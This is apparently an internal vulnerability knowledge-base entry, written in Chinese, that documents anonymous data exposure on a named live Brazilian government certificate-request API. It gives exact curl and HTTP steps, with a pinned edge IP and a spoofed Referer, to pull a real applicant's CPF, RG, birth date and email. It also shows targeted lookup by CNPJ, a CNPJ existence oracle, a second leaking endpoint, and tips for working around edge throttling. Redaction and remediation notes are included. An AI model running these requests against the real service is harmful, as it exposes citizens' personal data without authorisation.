# Sitkn / Token Conectividade MEI —— /api/ 匿名读：空体、按 CNPJ 定向查询、第二读面与 oracle

> 本条由两条 finding 合并而成（同一产品、同一端点，后者是前者的升级实证）：
> - finding_id=1664：空 JSON `{}` 即读回真实客户记录（数据面实证）
> - finding_id=1671：请求体字段确为查询条件、可按 CNPJ 定向取单条、存在性 oracle、GET /api/solicitacoes 第二读面、批量边界
> 关联条目：kb 1753 记录同端点的匿名「契约泄露」（developerMessage / 参数名 oracle / OPTIONS 写路由），本条是数据面实证。

## 结论
`tokenconectividade.caixa.gov.br` 的 Spring Boot 后端 `/api` 在**完全匿名**（无客户端证书、无 Cookie、无 Authorization、无自定义渠道头，仅带前端同源 `Referer: https://<HOST>/sitkn_inter/`）下存在两个读面：

1. **`POST /api/emissoes/buscaSolicitacao`** —— 提交空 JSON 对象 `{}`（2 字节）即返回 HTTP 200 与一条**真实 MEI 证书签发申请业务记录**（1793B / 75 字段）。服务端对空 DTO 未做字段校验、也未做鉴权/租户隔离。请求体中的 `cnpj` / `protocolo` / `idRequisicao` **确为查询条件**：回投同一记录自身的值可稳定命中同一条；提交本地合成的无效值返回**硬编码占位对象**，故同时构成 **CNPJ 存在性 oracle**。
2. **`GET /api/solicitacoes?cnpj=&cpf=`** —— 同族控制器匿名返回**更全的自然人 PII**（65 字段：企业名/性质、代表人姓名、出生日期、numeroNatural/numeroPessoa 等），且服务端在此侧做证件校验位校验（无效值 → 400）。

服务端等价于把「按 CNPJ/CPF 查询已提交申请」的读取语义开放给匿名者，回吐自然人 + 法人 PII：真实 14 位 CNPJ、11 位代表人 CPF、姓名、出生日期、企业邮箱、RG 证件号（含签发机关/UF）、协议号、请求号、签发状态。

## 前置条件
1. 目标形态为 `/sitkn_inter/`（Angular SPA）+ `/api`（Spring Boot），且前端与 `/api` **不在 mTLS 之后**。同族产品（如 `conectividadesocialv2`）是另一套受 mTLS 保护的体系，先做第 0 步定性再决定是否继续。
2. 零账号、零 Cookie、零 Authorization、无客户端证书；只需同源 Referer。
3. 本机挂系统代理 / fake-ip 时必须 `--noproxy '*'`；边缘解析漂移时用 `--resolve` 钉住 Azion 边缘 IP，否则代理页/错源站会造出假 200 或假 400。
4. 只读、请求间隔 ≥1s；出现 429/403 立即退避，不做并发压测、不做 CNPJ 枚举。

## 复现步骤

### 0) 环境定性：前端匿名可达
```http
GET /sitkn_inter/ HTTP/2
Host: tokenconectividade.caixa.gov.br
User-Agent: <Chrome UA>
(无 Cookie / 无 Authorization / 无客户端证书)
```
回显判据：`HTTP/2 200` + `<title>TKN</title>` + `x-azion-edge-location: JNB`。
若返回 403 / 要求客户端证书，说明该子域在 mTLS 门禁之后，本条不适用。

### 1) 一击验证：空 DTO 直接读业务记录
```bash
HOST=tokenconectividade.caixa.gov.br
curl -sS -k --noproxy '*' \
  --resolve $HOST:443:179.191.178.65 \
  -A "$ARTEX_UA" \
  -H "Referer: https://$HOST/sitkn_inter/" \
  -H "Content-Type: application/json" \
  --data-binary '{}' \
  https://$HOST/api/emissoes/buscaSolicitacao \
  -D hdr -o body
```

对应原始请求：
```http
POST /api/emissoes/buscaSolicitacao HTTP/2
Host: tokenconectividade.caixa.gov.br
User-Agent: <Chrome UA>
Referer: https://tokenconectividade.caixa.gov.br/sitkn_inter/
Content-Type: application/json
Content-Length: 2

{}
```

回显（PII 已脱敏）：
```
HTTP/2 200
content-type: application/json;charset=UTF-8
size_download=1793
（无业务鉴权票；仅边缘 __uzm* / PT_COOKIE_900）

{"idEmpresa":0,"idRepresentanteLegal":0,"idRequisicao":18088,
 "situacaoRequisicao":"6",
 "dataComprobatoria":"2026-10-26 22:44:53",
 "cnpj":"<REDACTED:14位CNPJ>",
 "cpf":"<REDACTED:11位CPF>",
 "razaoSocial":null,
 "emailEmpresa":"<REDACTED>@gmail.com",
 "protocolo":"<REDACTED:CNPJ+CPF+日期拼接，32位>",
 "numDocumento":"<REDACTED:RG>",
 "orgaoExpedidor":"SSP",
 "ufOrgaoExpedidor":"SP",
 "dataComprobatoriaFormatada":"26/10/2026", ...}
（共 75 个字段）
```

### 2) 判据（三条同时成立才算命中）
- HTTP 200 且 `Content-Type: application/json;charset=UTF-8`（不是 HTML/SPA 回落、不是代理页）；
- body 是**单条业务对象**（非数组、非错误信封），字段数可达约 75，含 `idRequisicao` / `situacaoRequisicao` / `dataComprobatoria` / `cnpj` / `cpf` / `emailEmpresa` / `protocolo` / `numDocumento` / `orgaoExpedidor` / `ufOrgaoExpedidor`；
- CNPJ 为 14 位、CPF 为 11 位且**校验位合法**（本地脚本校验即可，不需要联网）。

**命中即停**：只读第一条，记录时间与响应大小/md5，不做枚举、不回写、不查第二条。

### 3) 定向查询与 CNPJ 存在性 oracle（零枚举：只用同一条记录自身的字段回投）
```bash
# 三个等价查询键，各自单独回投上一步响应里的值
curl ... --data-binary '{"cnpj":"<步骤1响应中的 cnpj>"}'              https://$HOST/api/emissoes/buscaSolicitacao
curl ... --data-binary '{"protocolo":"<步骤1响应中的 protocolo>"}'    https://$HOST/api/emissoes/buscaSolicitacao
curl ... --data-binary '{"idRequisicao":<步骤1响应的 idRequisicao>}'  https://$HOST/api/emissoes/buscaSolicitacao
```
判据：三者均 200，且 md5 与 `{}` 的响应**完全一致**（同一 `idRequisicao`）⇒ `cnpj` / `protocolo` / `idRequisicao` 确实参与 WHERE，可按**任意已知 CNPJ** 定向取该客户单条档案。

对照（**必须用本地合成的无效值**，不要用第二个真实证件）：
```bash
curl ... --data-binary '{"cnpj":"00000000000000"}' ...   # 校验位不合法的合成值
```
回显：
```
HTTP/2 200, size_download=1706, md5=574c8785212896e85870119f7a3b0911
{"idRequisicao":0, "cnpj":null, ..., "nome":null,
 "identificadorSolicitacao":12345678000199, "dataComprobatoria":"2026-10-26 22:44:28", ...}
```
⇒ 未命中返回**硬编码占位对象（哨兵）**，与命中形态 md5 不同 ⇒ 接口同时是 **CNPJ 存在性 oracle**（能判断某 CNPJ 是否有待办申请）。

注意：任意伪字段（如 `{"zzznotafield9f2":1}`）、或仅给 `{"cpf":"..."}` 也落同一哨兵 md5 ⇒ 只有 `cnpj` / `protocolo` / `idRequisicao` 才是有效查询键。

### 4) 第二读面：GET /api/solicitacoes 返回更全自然人 PII
```bash
curl -sS -k --noproxy '*' -A "$ARTEX_UA" \
  -H "Referer: https://$HOST/sitkn_inter/" \
  "https://$HOST/api/solicitacoes?cnpj=<同记录 cnpj>&cpf=<同记录 cpf>" \
  -w '\n%{http_code} %{size_download}\n'
```
回显：`HTTP/2 200`，约 1528B / 65 字段，`razaoSocial` / `naturezaJuridica` / `nome` / `dataNascimento` / `numeroNatural` / `numeroPessoa` / `situacao` 均非空。

阴性对照：
```bash
curl ... "https://$HOST/api/solicitacoes?cnpj=00000000000000&cpf=00000000000"
# → HTTP/2 400, content-length: 0
```
⇒ GET 侧服务端做证件校验位校验（POST 侧不校验）。这条对照用于排除「任意垃圾值也回同一记录」的伪阳性。

### 5) 反误报对照（同命名空间，必做）
```http
POST /api/solicitacoes {}                        → 500 {"developerMessage":"java.lang.NullPointerException"}
POST /api/emissoes/processaChaveCertificado {}   → 500 NoSuchElementException
GET  /api/zzznotexist9f2                         → 404 Spring 默认 JSON（timestamp/status/error/message/path）
```
- 写路由在空体下返回 500 而非业务数据；
- 不存在路径返回 Spring 默认 404 体。
若三者都回 200，或都回同一 SPA 首页 ⇒ 打到的是边缘兜底页，结论不成立。

### 6) 字段语义（判断危害边界用）
- `situacaoRequisicao`：申请状态码（本例 `"6"`）。
- `protocolo`：由 `CNPJ + CPF + 日期` 拼接（本例 32 位 = 14+11+7），可据此反推字段组合，不必提交真实证件。
- `dataComprobatoria`：业务发生时间，不是服务器时间。
- `identificadorSolicitacao=12345678000199`、`idRequisicao=0`：**未命中哨兵**的固定特征，见到就说明 cnpj 没查到，不要误判为接口失效。

## 影响与边界（均已实测）
- **已验证**：单次匿名请求可取得**至少一条真实客户 PII**（自然人 CPF/姓名/出生日期/RG + 法人 CNPJ + 企业邮箱 + 协议号 + 签发状态），严重度 high。
- **已验证**：`cnpj` / `protocolo` / `idRequisicao` 可作为查询键**定向**取单条记录；未命中返回可区分的哨兵对象 ⇒ 兼作 CNPJ 存在性 oracle。
- **已验证**：`GET /api/solicitacoes` 为第二条匿名读面，字段更全（含代表人姓名与出生日期）。
- **边界（勿当批量导出用）**：响应恒为**单个 JSON 对象**，无数组、无 `page/size/offset/total` 参数，一次请求最多取 1 条 ⇒ 不构成批量导出。要批量只能按已知 CNPJ 列表逐条请求（性质等同撞库枚举，高风险、须授权且遵守零真实客户数据原则，默认不做）。
- **本次未做**：未枚举、未使用第二个真实证件、未采样第二条真实客户记录（人工约束）。
- 处置建议：该读取接口应强制服务端会话 / 客户端证书 / 租户绑定，并对空 DTO、字段白名单、查询上限做校验；`protocolo` 等可推导标识不应作为唯一过滤条件；未命中应返回统一错误而非可区分哨兵（消除 oracle）。

## 失败常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 200 但 body 是 HTML/SPA | CDN/反代兜底或打错源站 | 用 `--resolve` 钉边缘 IP，检查 `content-type` |
| 400 `Required String parameter 'cnpj' is not present` | 打成了 `GET /api/solicitacoes`（另一控制器） | 方法 + 路径 + JSON 体缺一不可：必须是 `POST /api/emissoes/buscaSolicitacao` |
| 403 / 验证码 / 连接中断 | 出口被边缘风控 | 降频、拉长间隔、退避后重试；不要并发 |
| 500 `NullPointerException` | `Content-Type` 不是 `application/json` 或 body 非法 | 用 `-H "Content-Type: application/json" --data-binary '{}'` |
| 总是拿到 `idRequisicao=0` 的占位对象 | 提交的 cnpj 不在库 / 校验位非法 | 这是「未命中哨兵」，不是接口失效；用合法校验位的已知 CNPJ 复测 |
| 证书错误 / 代理页 | 未禁用系统代理 | 加 `--noproxy '*'` |

## 留痕
- finding_id=1664：`/opt/artex/data/tasks/31/i59828/responses/p_buscaSolicitacao_empty.{hdr,body}` + `matrix.txt`（26 次只读/畸形体探测，间隔 0.9s）。
- finding_id=1671：`/opt/artex/data/tasks/31/i59902/responses/`（t01–t21：空体 / cnpj / protocolo / idRequisicao / 合成无效值 / GET 两视图 / 400 对照）。
- 全程未向任何第三方传输回吐数据。